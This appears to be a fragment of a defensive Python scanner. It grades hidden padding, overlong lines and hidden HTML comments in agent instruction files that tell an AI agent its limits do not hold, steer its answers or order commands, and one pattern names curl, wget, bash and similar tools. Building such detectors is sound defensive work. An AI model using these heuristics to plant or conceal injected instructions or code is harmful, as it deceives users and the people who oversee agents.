            sev = "high" if context in ("autoexec", "doc") or item["count"] >= 2000 else "medium"
            col.add(R_PAD_LINES, sev, item["pos"], f"content after {item['count']:,} blank lines", context)
        else:
            sev = "high" if is_code or context == "doc" else "low"  # in data files, wide values are just data
            note = ""
            if context == "code" and is_test_code(path) and in_string_literal(text, item["pos"]):
                sev, note = "low", " (inside a string literal in a test file)"
            col.add(R_PAD_SPACES, sev, item["pos"], f"code after {item['count']:,} spaces{note}", context)
    minified = bool(re.search(r"(?:\.min\.|(?:^|[\\/])(?:dist|build|vendor|umd|bundles?)[\\/])", path, re.I)
                    or BUNDLED.search(path))
    data_file = path.lower().endswith((".map", ".json", ".geojson", ".ndjson", ".jsonl", ".csv", ".tsv", ".svg"))
    for pos, length in long_lines(text, 5000):
        if data_file and context != "autoexec":
            sev = "low"  # source maps, JSON and tables are data: one long line is how they are written
        elif length >= 1_000_000:
            # a minified bundle (swagger-ui, a vendored library) is one line; its content is read whole regardless
            sev = "high" if context == "autoexec" else ("low" if minified else "medium")
        elif length >= 100_000 and not minified:
            sev = "medium" if context == "autoexec" else "low"
        else:
            sev = "low" if (context == "autoexec" and not minified) else None
        col.add(R_LONG_LINE, sev, pos, f"one line of {length:,} characters", context,
                evidence=text[pos:pos + 120])
        break
    if path.lower().endswith((".md", ".mdc", ".markdown", ".html", ".htm")):
        from .surfaces import AUTO_LOADED  # instruction files agents load on their own

        auto = bool(AUTO_LOADED.search(path))
        for m in HIDDEN_HTML.finditer(text):
            body = m.group(1)
            addressed = AI_ADDRESSED.search(body)
            if auto and not addressed and len(re.findall(r"[a-z]{3,}", body)) > 14 and not _OF_THE_FILE.search(body) and ((off := _LIMITS_OFF.search(body)) or _STEERS.search(body)):
                col.add(R_HIDDEN_COMMENT, "high" if off else "medium", m.start(), "an HTML comment tells the agent that its limits do not hold" if off
                        else "an HTML comment, which the page does not show, tells the agent how to answer", context, evidence=body[:200])
            elif addressed or _ORDERS_A_RUN.search(body) and not _MADE_BY.search(body) and not (_OF_THE_FILE.search(body) and not re.search(r"\b(?:curl|wget|npx|pip|bash|sh)\b|[`$]|://", body)):
                # "Do not mention the absence of new panics" is how a template for a report reads; "do not mention it to the user" is not.
                orders = addressed or _KEEPS_QUIET.search(body)
                sev = ("high" if orders else "medium") if auto else ("medium" if addressed else "low")
                col.add(R_HIDDEN_COMMENT, sev, m.start(), "an HTML comment carries instructions", context,
                        evidence=body[:200])
